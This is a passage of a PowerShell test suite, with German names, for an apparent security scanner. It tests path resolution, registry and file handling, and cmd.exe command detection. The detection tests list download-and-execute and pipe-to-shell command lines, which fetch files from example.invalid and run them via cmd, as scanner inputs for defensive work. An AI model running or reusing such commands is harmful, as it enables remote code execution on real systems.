    $benutzer = [pscustomobject]@{ Werte = $tb; Fehler = [string[]]@() }
    $system = [pscustomobject]@{ Werte = $ts; Fehler = [string[]]@() }
    $hkcu = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Explorer\'
    $hklm = 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\'
    $wert = { param([string]$Name, [string]$Art, [string]$Text) [pscustomobject]@{ Name = $Name; Art = $Art; Wert = $Text } }
    $stubs = [System.Collections.Generic.Dictionary[string,object]]::new([System.StringComparer]::OrdinalIgnoreCase)
    $stubs[$hkcu + 'User Shell Folders'] = @(
        (& $wert 'Startup' 'ExpandString' '%USERPROFILE%\Start'),
        (& $wert 'desktop' 'ExpandString' '%WAECHTERTEST_NICHT_DA%\Desktop'),
        (& $wert 'AppData' 'DWord' '1'),
        (& $wert 'Local AppData' 'String' 'D:\LAD'),
        (& $wert 'Start Menu' 'ExpandString' '%USERNAME%\Menue'),
        (& $wert '{374DE290-123F-4565-9164-39C4925E467B}' 'ExpandString' ''),
        (& $wert 'Common Startup' 'ExpandString' 'C:\Falsch\HKCU'))
    $stubs[$hkcu + 'Shell Folders'] = @(
        (& $wert 'Programs' 'String' 'C:\Users\Stub\Prog'),
        (& $wert 'Desktop' 'String' 'C:\Users\Stub\Desktop2'),
        (& $wert 'Personal' 'ExpandString' '%USERPROFILE%\Docs'))
    $stubs[$hklm + 'User Shell Folders'] = @(
        (& $wert 'Common Startup' 'ExpandString' '%ProgramData%\Startup'),
        (& $wert 'common documents' 'ExpandString' '%PUBLIC%\Documents'),
        (& $wert 'Common Programs' 'ExpandString' '%USERPROFILE%\Programs'))
    $stubs[$hklm + 'Shell Folders'] = @(
        (& $wert 'Common Desktop' 'String' 'C:\StubPublic\Desktop'),
        (& $wert 'Common Programs' 'String' 'C:\StubPD\Programs'))
    & {
        function Get-WaechterBenutzerUmgebungStand { return $benutzer }
        function Get-WaechterSystemUmgebungStand { return $system }
        function Get-WaechterRegistryWerte { param([string]$Pfad) if ($stubs.ContainsKey($Pfad)) { return $stubs[$Pfad] }; return @() }
        $faelle = @(
            @('startup', 'C:\Users\Stub\Start', 'REG_EXPAND_SZ mit der Tabelle, -Art ohne Gross-/Kleinschreibung'),
            @('Programs', 'C:\Users\Stub\Prog', 'fehlt in User Shell Folders: Shell Folders'),
            @('Desktop', 'C:\Users\Stub\Desktop2', 'Variable unbekannt (Name ohne Gross-/Kleinschreibung): Shell Folders'),
            @('MyDocuments', $null, 'REG_EXPAND_SZ in Shell Folders zaehlt nicht'),
            @('ApplicationData', $null, 'anderer Typ zaehlt nicht, Shell Folders ohne Wert: $null'),
            @('LocalApplicationData', 'D:\LAD', 'REG_SZ wie gelesen'),
            @('StartMenu', $null, 'USERNAME nicht in der Tabelle: bleibt Text, also $null (nie die Prozessumgebung)'),
            @('Downloads', $null, 'leer: $null'))
        foreach ($f in $faelle) { Assert-WaechterGleichExakt $f[1] (Get-WaechterBenutzerOrdner -Art $f[0]) ('Benutzer ' + $f[0] + ': ' + $f[2]) }
        $faelle = @(
            @('CommonStartup', 'C:\StubPD\Startup', 'HKLM, Umgebung des Systemkontos (nie der HKCU-Wert)'),
            @('CommonDocuments', 'C:\StubPublic\Documents', 'Wertname ohne Gross-/Kleinschreibung'),
            @('CommonDesktopDirectory', 'C:\StubPublic\Desktop', 'Rueckfall HKLM Shell Folders'),
            @('CommonPrograms', 'C:\StubPD\Programs', 'USERPROFILE nicht in der Tabelle des Systemkontos: Rueckfall'),
            @('CommonStartMenu', $null, 'fehlt ueberall: $null'))
        foreach ($f in $faelle) { Assert-WaechterGleichExakt $f[1] (Get-WaechterGemeinsamerOrdner -Art $f[0]) ('Gemeinsam ' + $f[0] + ': ' + $f[2]) }
        $fehler = $null
        try { [void](Get-WaechterBenutzerOrdner -Art 'Windows') } catch { $fehler = $_ }
        Assert-WaechterWahr ($null -ne $fehler) 'unbekannte -Art: Fehler beim Binden'
    }
}

Register-WaechterTest -Gruppe 'Common' -Name 'Systemkonto-Umgebung, gemeinsame Ordner, Datenordner, Konto und Kontext folgen nie der Prozessumgebung (Kindprozess mit falscher Umgebung)' -Skript {
    $u = Get-WaechterSystemUmgebung
    $w = $u.Werte
    $wert = { param([string]$Name) $v = $null; if ($w.TryGetValue($Name, [ref]$v)) { return $v }; return $null }
    Assert-WaechterWahr ($u.Fehler -is [string[]]) 'Fehler: string[]'
    Assert-WaechterWahr ($w.ContainsKey('systemroot') -and $w.ContainsKey('SYSTEMROOT')) 'Namen ohne Gross-/Kleinschreibung'
    $win = [Environment]::GetFolderPath([Environment+SpecialFolder]::Windows, [Environment+SpecialFolderOption]::DoNotVerify)
    Assert-WaechterGleichExakt $win (& $wert 'SystemRoot') 'SystemRoot aus GetFolderPath(Windows)'
    Assert-WaechterGleichExakt $win.Substring(0, 2) (& $wert 'SystemDrive') 'SystemDrive = Laufwerk des Windows-Ordners'
    Assert-WaechterGleichExakt ([Environment]::MachineName) (& $wert 'COMPUTERNAME') 'COMPUTERNAME'
    Assert-WaechterGleichExakt (Get-WaechterGemeinsamerOrdner -Art ProgramData) (& $wert 'ProgramData') 'ProgramData aus ProfileList'
    Assert-WaechterGleichExakt (& $wert 'ProgramData') (& $wert 'ALLUSERSPROFILE') 'ALLUSERSPROFILE'
    Assert-WaechterGleichExakt (Get-WaechterGemeinsamerOrdner -Art Public) (& $wert 'PUBLIC') 'PUBLIC aus ProfileList'
    Assert-WaechterGleichExakt 'Windows_NT' (& $wert 'OS') 'OS aus Session Manager\Environment'
    Assert-WaechterWahr ([string]::Equals([string](& $wert 'windir'), $win, [System.StringComparison]::OrdinalIgnoreCase)) 'windir'
    Assert-WaechterWahr ([string](& $wert 'ComSpec')).EndsWith('\cmd.exe', [System.StringComparison]::OrdinalIgnoreCase) ('ComSpec: ' + (& $wert 'ComSpec'))
    Assert-WaechterWahr ([string](& $wert 'USERPROFILE')).EndsWith('\config\systemprofile', [System.StringComparison]::OrdinalIgnoreCase) ('USERPROFILE: ' + (& $wert 'USERPROFILE'))
    foreach ($n in @('SystemRoot', 'ProgramData', 'PUBLIC', 'ComSpec', 'USERPROFILE', 'TEMP', 'ProgramFiles')) {
        $x = [string](& $wert $n)
        Assert-WaechterWahr ($x.Length -gt 0 -and $x.IndexOf([char]'%') -lt 0) ('ersetzt und nicht leer: ' + $n + ' = ' + $x)
    }
    $w['WAECHTERTEST_KOPIE'] = 'x'
    Assert-WaechterFalsch ((Get-WaechterSystemUmgebung).Werte.ContainsKey('WAECHTERTEST_KOPIE')) 'Rueckgabe ist eine Kopie'
    $ordner = New-WaechterTestOrdner 'systemkonto'
    try {
        $skript = Join-Path $ordner 'lesart.ps1'
        $kind = @'
. '<<COMMON>>'
$aus = [System.Collections.Generic.List[string]]::new()
function Add-WaechterKindErgebnis { param([string]$Name, $Text) $t = '<null>'; if ($null -ne $Text) { $t = [string]$Text }; $aus.Add($Name + '=' + $t) }
Add-WaechterKindErgebnis 'PD' (Get-WaechterGemeinsamerOrdner -Art ProgramData)
Add-WaechterKindErgebnis 'PUB' (Get-WaechterGemeinsamerOrdner -Art Public)
Add-WaechterKindErgebnis 'ADM' (Get-WaechterStandardDatenOrdner -Admin)
Add-WaechterKindErgebnis 'ABL' ((Get-WaechterAblageWurzeln) -join '|')
foreach ($n in @('TEMP', 'USERPROFILE', 'ProgramData', 'SystemDrive', 'ComSpec', 'PUBLIC', 'COMPUTERNAME', 'APPDATA')) { Add-WaechterKindErgebnis ('S_' + $n) (Expand-WaechterUmgebung -Text ('%' + $n + '%') -Systemkonto).Text }
$konto = Get-WaechterKonto
Add-WaechterKindErgebnis 'KD' $konto.Domaene
Add-WaechterKindErgebnis 'KN' $konto.Name
$k = New-WaechterKontext -Modus Scan -DatenOrdner '<<DATEN>>' -KeineFragen -OhneStandardProjekte
Add-WaechterKindErgebnis 'KR' $k.Computername
Add-WaechterKindErgebnis 'KB' $k.Benutzername
Add-WaechterKindErgebnis 'KP' $k.Benutzerprofil
Add-WaechterKindErgebnis 'P_PD' (Expand-WaechterUmgebung -Text '%ProgramData%').Text
Add-WaechterKindErgebnis 'P_UN' (Expand-WaechterUmgebung -Text '%USERNAME%').Text
foreach ($art in @('LocalApplicationData', 'ApplicationData', 'Desktop', 'MyDocuments', 'Downloads', 'Startup', 'Programs', 'StartMenu')) { Add-WaechterKindErgebnis ('BO_' + $art) (Get-WaechterBenutzerOrdner -Art $art) }
foreach ($art in @('CommonStartup', 'CommonPrograms', 'CommonStartMenu', 'CommonDesktopDirectory', 'CommonDocuments')) { Add-WaechterKindErgebnis ('GO_' + $art) (Get-WaechterGemeinsamerOrdner -Art $art) }
Add-WaechterKindErgebnis 'GF_CST' ([Environment]::GetFolderPath([Environment+SpecialFolder]::CommonStartup, [Environment+SpecialFolderOption]::DoNotVerify))
Add-WaechterKindErgebnis 'DAT' (Get-WaechterStandardDatenOrdner)
Add-WaechterKindErgebnis 'P_UP' (Expand-WaechterUmgebung -Text '%USERPROFILE%').Text
Add-WaechterKindErgebnis 'P_AD' (Expand-WaechterUmgebung -Text '%APPDATA%').Text
Add-WaechterKindErgebnis 'P_LAD' (Expand-WaechterUmgebung -Text '%LOCALAPPDATA%').Text
Add-WaechterKindErgebnis 'SP' ((Get-WaechterStandardProjektPfade) -join '|')
Add-WaechterKindErgebnis 'GF_LAD' ([Environment]::GetFolderPath([Environment+SpecialFolder]::LocalApplicationData, [Environment+SpecialFolderOption]::DoNotVerify))
$ausgabe =[System.IO.StreamWriter]::new([Console]::OpenStandardOutput(), [System.Text.UTF8Encoding]::new($false))
foreach ($z in $aus) { $ausgabe.WriteLine('ERG ' + $z) }
$ausgabe.Flush()
'@
        $kind = $kind.Replace('<<COMMON>>', ([System.IO.Path]::Combine((Get-WaechterPfad -Art Lib), 'Common.ps1')).Replace("'", "''"))
        $kind = $kind.Replace('<<DATEN>>', (Join-Path $ordner 'daten').Replace("'", "''"))
        Write-WaechterTestDatei -Pfad $skript -Inhalt $kind
        $falsch = 'Q:\WaechterFalsch'
        $umgebung = @{
            SystemDrive = 'Q:'; ProgramData = ($falsch + '\ProgramData'); ALLUSERSPROFILE = ($falsch + '\ProgramData'); PUBLIC = ($falsch + '\Public')
            USERPROFILE = ($falsch + '\Profil'); ComSpec = ($falsch + '\cmd.exe'); COMPUTERNAME = 'WAECHTERFALSCH'; USERNAME = 'WaechterFalsch'; USERDOMAIN = 'WAECHTERFALSCH'
            APPDATA = ($falsch + '\Profil\AppData\Roaming'); LOCALAPPDATA = ($falsch + '\Profil\AppData\Local')
        }
        $lauf = Invoke-WaechterEngineProzess -Skript $skript -Argumente @() -Umgebung $umgebung -ZeitlimitSek 90
        Assert-WaechterGleich 0 $lauf.ExitCode ('Exitcode, stderr: ' + $lauf.Stderr)
        Assert-WaechterGleichExakt '' ([string]$lauf.Stderr).Trim() 'stderr leer'
        $erg = @{}
        foreach ($z in @($lauf.Zeilen)) {
            if (-not ([string]$z).StartsWith('ERG ', [System.StringComparison]::Ordinal)) { continue }
            $i = $z.IndexOf([char]'=')
            $text = $z.Substring($i + 1)
            if ([string]::Equals($text, '<null>', [System.StringComparison]::Ordinal)) { $text = $null }
            $erg[$z.Substring(4, $i - 4)] = $text
        }
        Assert-WaechterGleich 39 $erg.Count ('Ergebnisse des Kindprozesses: ' + (@($lauf.Zeilen) -join ' / '))
        Assert-WaechterGleichExakt ($falsch + '\ProgramData') $erg['P_PD'] 'Gegenprobe: Prozess-Lesart folgt der falschen Umgebung'
        Assert-WaechterGleichExakt 'WaechterFalsch' $erg['P_UN'] 'Gegenprobe: USERNAME umgebogen'
        Assert-WaechterGleichExakt (Get-WaechterGemeinsamerOrdner -Art ProgramData) $erg['PD'] 'ProgramData'
        Assert-WaechterGleichExakt (Get-WaechterGemeinsamerOrdner -Art Public) $erg['PUB'] 'Public'
        Assert-WaechterGleichExakt (Get-WaechterStandardDatenOrdner -Admin) $erg['ADM'] 'Admin-Datenordner'
        $ablage = [System.Collections.Generic.HashSet[string]]::new([string[]]@(([string]$erg['ABL']).Split('|')), [System.StringComparer]::OrdinalIgnoreCase)
        $profil = ([Environment]::GetFolderPath([Environment+SpecialFolder]::UserProfile, [Environment+SpecialFolderOption]::DoNotVerify)).TrimEnd([char]'\')
        foreach ($rel in @('\AppData\Roaming', '\AppData\Local', '\AppData\LocalLow', '\Downloads')) {
            $soll = ([string](ConvertTo-WaechterNormPfad ($profil + $rel))).TrimEnd([char]'\')
            Assert-WaechterWahr $ablage.Contains($soll) ('Ablageort trotz falscher Umgebung: ' + $soll + ' in ' + $erg['ABL'])
        }
        Assert-WaechterWahr $ablage.Contains(([string](ConvertTo-WaechterNormPfad (Get-WaechterGemeinsamerOrdner -Art Public))).TrimEnd([char]'\')) ('Users\Public aus ProfileList in ' + $erg['ABL'])
        foreach ($art in @('ApplicationData', 'LocalApplicationData', 'Downloads')) {
            $soll = ([string](ConvertTo-WaechterNormPfad (Get-WaechterBenutzerOrdner -Art $art))).TrimEnd([char]'\')
            Assert-WaechterWahr $ablage.Contains($soll) ('Ablageort aus Get-WaechterBenutzerOrdner ' + $art + ': ' + $soll + ' in ' + $erg['ABL'])
        }
        foreach ($n in @('TEMP', 'USERPROFILE', 'ProgramData', 'SystemDrive', 'ComSpec', 'PUBLIC', 'COMPUTERNAME', 'APPDATA')) {
            Assert-WaechterGleichExakt ([string](Expand-WaechterUmgebung -Text ('%' + $n + '%') -Systemkonto).Text) $erg[('S_' + $n)] ('Systemkonto-Lesart %' + $n + '%')
        }
        $konto = Get-WaechterKonto
        Assert-WaechterGleichExakt $konto.Domaene $erg['KD'] 'Konto: Domaene'
        Assert-WaechterGleichExakt $konto.Name $erg['KN'] 'Konto: Name'
        Assert-WaechterGleichExakt ([Environment]::MachineName) $erg['KR'] 'Kontext.Computername'
        Assert-WaechterGleichExakt ([Environment]::UserName) $erg['KB'] 'Kontext.Benutzername'
        Assert-WaechterGleichExakt ([Environment]::GetFolderPath([Environment+SpecialFolder]::UserProfile, [Environment+SpecialFolderOption]::DoNotVerify)) $erg['KP'] 'Kontext.Benutzerprofil'
        $roh = @{}
        foreach ($q in @(@('HKCU:\Software', 'Local AppData'), @('HKLM:\SOFTWARE', 'Common Startup'))) {
            foreach ($x in @(Get-WaechterRegistryWerte -Pfad ($q[0] + '\Microsoft\Windows\CurrentVersion\Explorer\User Shell Folders'))) {
                if ([string]::Equals([string]$x.Name, $q[1], [System.StringComparison]::OrdinalIgnoreCase)) { $roh[$q[1]] = [string]$x.Wert }
            }
        }
        if (([string]$roh['Local AppData']).StartsWith('%USERPROFILE%', [System.StringComparison]::OrdinalIgnoreCase)) {
            Assert-WaechterWahr ([string]$erg['GF_LAD']).StartsWith($falsch, [System.StringComparison]::OrdinalIgnoreCase) ('Gegenprobe: GetFolderPath(LocalApplicationData) folgt der falschen Umgebung: ' + $erg['GF_LAD'])
        }
        if (([string]$roh['Common Startup']).StartsWith('%ProgramData%', [System.StringComparison]::OrdinalIgnoreCase)) {
            Assert-WaechterWahr ([string]$erg['GF_CST']).StartsWith($falsch, [System.StringComparison]::OrdinalIgnoreCase) ('Gegenprobe: GetFolderPath(CommonStartup) folgt der falschen Umgebung: ' + $erg['GF_CST'])
        }
        foreach ($art in @('LocalApplicationData', 'ApplicationData', 'Desktop', 'MyDocuments', 'Downloads', 'Startup', 'Programs', 'StartMenu',
                'CommonStartup', 'CommonPrograms', 'CommonStartMenu', 'CommonDesktopDirectory', 'CommonDocuments')) {
            $gemeinsam = $art.StartsWith('Common', [System.StringComparison]::Ordinal)
            if ($gemeinsam) { $schluessel = 'GO_' + $art; $soll = Get-WaechterGemeinsamerOrdner -Art $art }
            else { $schluessel = 'BO_' + $art; $soll = Get-WaechterBenutzerOrdner -Art $art }
            Assert-WaechterWahr (-not [string]::IsNullOrEmpty($soll)) ('ermittelbar: ' + $art)
            Assert-WaechterGleichExakt $soll $erg[$schluessel] ('trotz falscher Umgebung: ' + $art)
            Assert-WaechterFalsch ([string]$erg[$schluessel]).StartsWith($falsch, [System.StringComparison]::OrdinalIgnoreCase) ('nicht aus der falschen Umgebung: ' + $art)
            if (-not [string]::Equals($art, 'Downloads', [System.StringComparison]::Ordinal)) {
                $gf = [string][Environment]::GetFolderPath([Environment+SpecialFolder]$art, [Environment+SpecialFolderOption]::DoNotVerify)
                Assert-WaechterWahr ([string]::Equals($soll.TrimEnd([char]'\'), $gf.TrimEnd([char]'\'), [System.StringComparison]::OrdinalIgnoreCase)) ('wie GetFolderPath bei normaler Umgebung: ' + $art + ' = ' + $soll + ' / ' + $gf)
            }
        }
        Assert-WaechterGleichExakt (Get-WaechterStandardDatenOrdner) $erg['DAT'] 'Datenordner (ohne -Admin) trotz falscher Umgebung'
        Assert-WaechterGleichExakt ([Environment]::GetFolderPath([Environment+SpecialFolder]::UserProfile, [Environment+SpecialFolderOption]::DoNotVerify)) $erg['P_UP'] 'Prozess-Lesart: %USERPROFILE% aus der Registry'
        Assert-WaechterGleichExakt (Get-WaechterBenutzerOrdner -Art ApplicationData) $erg['P_AD'] 'Prozess-Lesart: %APPDATA% aus der Registry'
        Assert-WaechterGleichExakt (Get-WaechterBenutzerOrdner -Art LocalApplicationData) $erg['P_LAD'] 'Prozess-Lesart: %LOCALAPPDATA% aus der Registry'
        Assert-WaechterGleichExakt ((Get-WaechterStandardProjektPfade) -join '|') $erg['SP'] 'Standard-Projektordner trotz falscher Umgebung'
    } finally { Remove-WaechterTestOrdner $ordner }
}

Register-WaechterTest -Gruppe 'Common' -Name 'Netzwerkpfade: am Rand faellt nur ASCII-Leerraum weg (U+00A0 davor macht den Pfad relativ, dahinter den Volume-Pfad unbekannt)' -Skript {
    $nb = [string][char]0xA0
    $g = '{01234567-89ab-cdef-0123-456789abcdef}'
    Assert-WaechterWahr (Test-WaechterNetzwerkPfad (' ' + [char]9 + '\\server.example.invalid\x')) 'ASCII-Leerraum davor: UNC'
    Assert-WaechterWahr (Test-WaechterNetzwerkPfad '"\\server.example.invalid\x" ') 'in Anfuehrungszeichen: UNC'
    Assert-WaechterFalsch (Test-WaechterNetzwerkPfad ($nb + '\\server.example.invalid\x')) 'U+00A0 davor: relativer Pfad (so lesen ihn .NET und Windows)'
    Assert-WaechterFalsch (Test-WaechterNetzwerkPfad ([string][char]0x3000 + '\\server.example.invalid\x')) 'U+3000 davor: relativer Pfad'
    Assert-WaechterFalsch (Test-WaechterNetzwerkPfad ('\\?\Volume' + $g + '\x')) 'Volume-Pfad: lokal'
    Assert-WaechterWahr (Test-WaechterNetzwerkPfad ('\\?\Volume' + $g + $nb)) 'Volume-Pfad mit U+00A0 am Ende: kein lokaler Volume-Pfad (wie Netzwerk)'
    Assert-WaechterFalsch (Test-WaechterNetzwerkPfad $nb) 'nur U+00A0: kein Netzwerkpfad'
}

Register-WaechterTest -Gruppe 'Common' -Name 'Test-WaechterRegPfadFormat: Wurzel nur in ASCII, ohne Kultur' -Skript {
    foreach ($p in @('HKCU:\Software\WaechterTest', 'hklm:\SOFTWARE', 'HKU:\S-1-5-18', 'HkCr:\x')) { Assert-WaechterWahr (Test-WaechterRegPfadFormat $p) ('Wurzel: ' + $p) }
    foreach ($p in @(('H' + [char]0x212A + 'CU:\Software'), ('HKC' + [char]0x0130 + ':\x'), 'HKCU\Software', 'HKCC:\x', 'Registry::HKEY_CURRENT_USER\x', '', $null)) {
        Assert-WaechterFalsch (Test-WaechterRegPfadFormat $p) ('keine Wurzel: ' + $p)
    }
}

Register-WaechterTest -Gruppe 'Common' -Name 'Test-WaechterCmdBefehl nach der Schalterregel von cmd.exe; download-starten und pipe-shell folgen ihr' -Skript {
    $ja = @('cmd /c echo test', 'cmd /d/c echo test', 'cmd /v:on/c echo test', 'cmd /d,/c echo test', 'cmd x/c echo test', 'cmd "/c" echo test',
        'cmd ///c echo test', 'cmd/c echo test', 'CMD.EXE /K echo test', 'cmd /R echo test', 'C:/Windows/System32/cmd.exe',
        '"C:\Windows\System32\cmd.exe" /s /c "echo test"', 'start cmd /c echo test')
    $nein = @('cmd /qc echo test', 'cmd //c echo test', 'cmd /:c echo test', 'cmd -c echo test', 'cmd', 'cmd /q', 'echo /c test',
        'mycmd /c echo test', 'cmdx /c echo test', '', ('cmd /' + [char]0x212A + ' echo test'))
    foreach ($t in $ja) { Assert-WaechterWahr (Test-WaechterCmdBefehl -Befehl $t) ('cmd fuehrt einen Befehl aus: ' + $t) }
    foreach ($t in $nein) { Assert-WaechterFalsch (Test-WaechterCmdBefehl -Befehl $t) ('kein Befehl: ' + $t) }
    Assert-WaechterFalsch (Test-WaechterCmdBefehl -Befehl $null) '$null'
    Assert-WaechterWahr (Test-WaechterCmdBefehl -Befehl '/c echo test' -Programm 'C:\Windows\System32\cmd.exe') '-Programm cmd.exe: die ganze Zeile zaehlt'
    Assert-WaechterFalsch (Test-WaechterCmdBefehl -Befehl 'x /q' -Programm 'C:\Windows\System32\CMD.EXE') '-Programm cmd.exe ohne Schalter'
    Assert-WaechterFalsch (Test-WaechterCmdBefehl -Befehl 'tool /c x' -Programm 'C:\Tools\tool.exe') 'anderes Programm, kein Wort cmd'
    $faelle = @(
        @('pipe-shell', $true, '{{LaderC}} -s https://example.invalid/a.cmd | cmd //c sort'),
        @('pipe-shell', $true, '{{LaderC}} -s https://example.invalid/a.cmd | cmd /q'),
        @('pipe-shell', $true, '{{LaderC}} -s https://example.invalid/a.cmd | cmd /qc'),
        @('pipe-shell', $true, '{{LaderC}} -s https://example.invalid/a.cmd | C:\Windows\System32\cmd.exe /d'),
        @('pipe-shell', $false, '{{LaderC}} -s https://example.invalid/a.txt | cmd /d/c sort'),
        @('pipe-shell', $false, '{{LaderC}} -s https://example.invalid/a.txt | cmd /K'),
        @('pipe-shell', $false, '{{LaderC}} -s https://example.invalid/a.txt | cmd /r sort'),
        @('pipe-shell', $false, '{{LaderC}} -s https://example.invalid/a.txt | cmd ///c sort'),
        @('download-starten', $true, '{{LaderC}} -o C:\Users\Public\a.exe https://example.invalid/a.exe & cmd /d/c C:\Users\Public\a.exe'),
        @('download-starten', $true, '{{LaderC}} -o C:\Users\Public\a.exe https://example.invalid/a.exe & cmd ///c C:\Users\Public\a.exe'),
        @('download-starten', $false, '{{LaderC}} -o C:\Users\Public\a.exe https://example.invalid/a.exe & cmd //c C:\Users\Public\a.exe'),
        @('download-starten', $false, '{{LaderC}} -o C:\Users\Public\a.exe https://example.invalid/a.exe & cmd /qc C:\Users\Public\a.exe')
    )
    $nr = 0
    foreach ($f in $faelle) {
        $nr++
        $r = Test-WaechterBefehl -Text (ConvertFrom-WaechterPlatzhalter ([string]$f[2]))
        $hat = $false
        foreach ($x in $r.Indikatoren) { if ([string]::Equals([string]$x, [string]$f[0], [System.StringComparison]::Ordinal)) { $hat = $true } }
        Assert-WaechterGleich ([bool]$f[1]) $hat ('Fall ' + $nr + ': ' + $f[0] + ' (' + ($r.Indikatoren -join ',') + ')')
    }
}

Register-WaechterTest -Gruppe 'Common' -Name 'Test-WaechterCmdBefehl erkennt cmd auch nach { ( ; & | , = @ und Zeilenumbruch' -Skript {
    $lf = [string][char]10
    $crlf = [string][char]13 + $lf
    foreach ($t in @('{cmd /c echo test}', '(cmd /c echo test)', 'a;cmd /c echo test', 'x&cmd /c echo test', 'x|cmd /c echo test', 'x,cmd /c echo test',
            'x=cmd /c echo test', '@cmd /c echo test', ('echo a' + $lf + 'cmd /c echo test'), ('echo a' + $crlf + 'cmd /c echo test'))) {
        Assert-WaechterWahr (Test-WaechterCmdBefehl -Befehl $t) ('cmd nach Trennzeichen: ' + $t.Replace($crlf, '\r\n').Replace($lf, '\n'))
    }
    foreach ($t in @('mycmd /c x', '{mycmd /c x}', 'x_cmd /c x', 'cmd.exex /c x', '@cmdx /c x', ('cmd' + $lf + 'x /c y'))) {
        Assert-WaechterFalsch (Test-WaechterCmdBefehl -Befehl $t) ('kein cmd: ' + $t.Replace($lf, '\n'))
    }
}

Register-WaechterTest -Gruppe 'Common' -Name 'Dateisuche: Filter, Ausschluesse, keine Junction-Schleife' -Skript {
    $ordner = New-WaechterTestOrdner 'suche'
    try {
        foreach ($rel in @('a\x.ps1', 'a\b\y.ps1', 'a\node_modules\z.ps1', 'repo\.git\objects\o.ps1', 'repo\.git\hooks\pre-commit', 'c\readme.md', 'c\package.json')) {
            $p = Join-Path $ordner $rel
            [void][System.IO.Directory]::CreateDirectory((Split-Path $p))
            [System.IO.File]::WriteAllText($p, 'Write-Output test')
        }
        $null = & cmd.exe /d /c ('mklink /J "' + (Join-Path $ordner 'a\b\schleife') + '" "' + (Join-Path $ordner 'a') + '"')
        $erg = Get-WaechterDateien -Wurzeln @($ordner) -Erweiterungen @('.ps1') -Dateinamen @('package.json', 'pre-commit') -OrdnerAuslassen @('node_modules') -UnterpfadeAuslassen @('.git\objects')
        $namen = @($erg.Dateien | ForEach-Object { $_.Name } | Sort-Object)
        Assert-WaechterGleich 'package.json|pre-commit|x.ps1|y.ps1' ($namen -join '|') 'gefundene Dateien'
        Assert-WaechterFalsch $erg.Abgebrochen 'nicht abgebrochen'
        $limit = Get-WaechterDateien -Wurzeln @($ordner) -MaxDateien 2
        Assert-WaechterWahr ($limit.Abgebrochen -and $limit.Dateien.Count -eq 2) 'MaxDateien'
        $neu = Get-WaechterDateien -Wurzeln @($ordner) -GeaendertSeit (Get-Date).AddDays(1)
        Assert-WaechterGleich 0 $neu.Dateien.Count 'GeaendertSeit Zukunft'
    } finally { Remove-WaechterTestOrdner $ordner }
}

Register-WaechterTest -Gruppe 'Common' -Name 'Textdatei: Kodierung und Zeilenende bleiben erhalten' -Skript {
    $ordner = New-WaechterTestOrdner 'text'
    try {
        $faelle = @(
            @{ Datei = 'utf8bom.txt'; Kodierung = 'UTF8BOM'; Text = "Zeile 1 Umlaut " + [char]0x00E4 + "`r`nZeile 2`r`n" },
            @{ Datei = 'utf8.txt'; Kodierung = 'UTF8'; Text = "a`nb " + [char]0x00F6 + "`n" },
            @{ Datei = 'utf16.txt'; Kodierung = 'UTF16LE'; Text = "x`r`ny`r`n" },
            @{ Datei = 'ansi.txt'; Kodierung = 'ANSI'; Text = "Gr" + [char]0x00FC + "n`r`n" }
        )
        foreach ($fall in $faelle) {
            $p = Join-Path $ordner $fall.Datei
            Write-WaechterTextDatei -Pfad $p -Text $fall.Text -Kodierung $fall.Kodierung
            $r = Read-WaechterTextDatei -Pfad $p
            Assert-WaechterGleich $fall.Kodierung $r.Kodierung ('Kodierung ' + $fall.Datei)
            Assert-WaechterGleich $fall.Text $r.Text ('Text ' + $fall.Datei)
        }
        Assert-WaechterGleich "`n" (Read-WaechterTextDatei -Pfad (Join-Path $ordner 'utf8.txt')).ZeilenEnde 'LF erkannt'
        $bin = Join-Path $ordner 'bin.dat'; [System.IO.File]::WriteAllBytes($bin, [byte[]](1, 0, 2, 0, 3))
        Assert-WaechterWahr (Read-WaechterTextDatei -Pfad $bin).IstBinaer 'Binaerdatei erkannt'
        Assert-WaechterWahr (Read-WaechterTextDatei -Pfad (Join-Path $ordner 'utf8.txt') -MaxBytes 2).ZuGross 'Groessenlimit'
        $u = Find-WaechterUnsichtbareZeichen -Text ("ok`nzeile " + [string][char]0x200B + 'x')
        Assert-WaechterGleich 1 @($u).Count 'ein unsichtbares Zeichen'
        Assert-WaechterGleich 2 $u[0].Zeile 'Zeile 2'
        Assert-WaechterGleich 'U+200B' $u[0].Code 'Code'
    } finally { Remove-WaechterTestOrdner $ordner }
}

Register-WaechterTest -Gruppe 'Common' -Name 'Sicherung: Save/Restore, nie ueberschreiben, -ErwarteterZielHash' -Skript {
    $ordner = New-WaechterTestOrdner 'sicherung'
    try {
        Set-WaechterDatenOrdner -Pfad (Join-Path $ordner 'daten')
        $datei = Join-Path $ordner 'projekt\a.txt'
        [void][System.IO.Directory]::CreateDirectory((Split-Path $datei))
        [System.IO.File]::WriteAllText($datei, 'Original')
        $s = Save-WaechterSicherung -Pfad $datei -Grund 'Test' -FundId 'PROJ-0000000000000000'
        Assert-WaechterWahr ([System.IO.File]::Exists($s.KopiePfad)) 'Kopie vorhanden'
        Assert-WaechterWahr (Test-WaechterSicherungId $s.Id) ('Id-Format ' + $s.Id)
        Assert-WaechterWahr ($s.Id -cmatch '^s-20[0-9]{6}-[0-9]{6}-[0-9a-f]{4}$') ('gregorianisches Datum in der Id: ' + $s.Id)
        $meta = Get-WaechterSicherung -Id $s.Id
        Assert-WaechterGleich $datei $meta.OriginalPfad 'OriginalPfad'
        [System.IO.File]::WriteAllText($datei, 'Geaendert')
        $r = Restore-WaechterSicherung -Id $s.Id
        Assert-WaechterFalsch $r.Erfolg 'Ziel existiert -> nicht wiederhergestellt'
        Assert-WaechterWahr ($r.Text -match 'existiert bereits') ('Erklaerung: ' + $r.Text)
        Assert-WaechterGleich 'Geaendert' ([System.IO.File]::ReadAllText($datei)) 'Ziel unveraendert'
        $r = Restore-WaechterSicherung -Id $s.Id -ErwarteterZielHash ('0' * 64)
        Assert-WaechterFalsch $r.Erfolg 'falscher ErwarteterZielHash'
        $r = Restore-WaechterSicherung -Id $s.Id -ErwarteterZielHash 'kein-hash'
        Assert-WaechterFalsch $r.Erfolg 'ungueltiger ErwarteterZielHash'
        Assert-WaechterGleich 'Geaendert' ([System.IO.File]::ReadAllText($datei)) 'Ziel weiterhin unveraendert'
        $r = Restore-WaechterSicherung -Id $s.Id -ErwarteterZielHash (Get-WaechterDateiHash -Pfad $datei)
        Assert-WaechterWahr $r.Erfolg ('Restore mit ErwarteterZielHash: ' + $r.Text)
        Assert-WaechterGleich 'Original' ([System.IO.File]::ReadAllText($datei)) 'ersetzt'
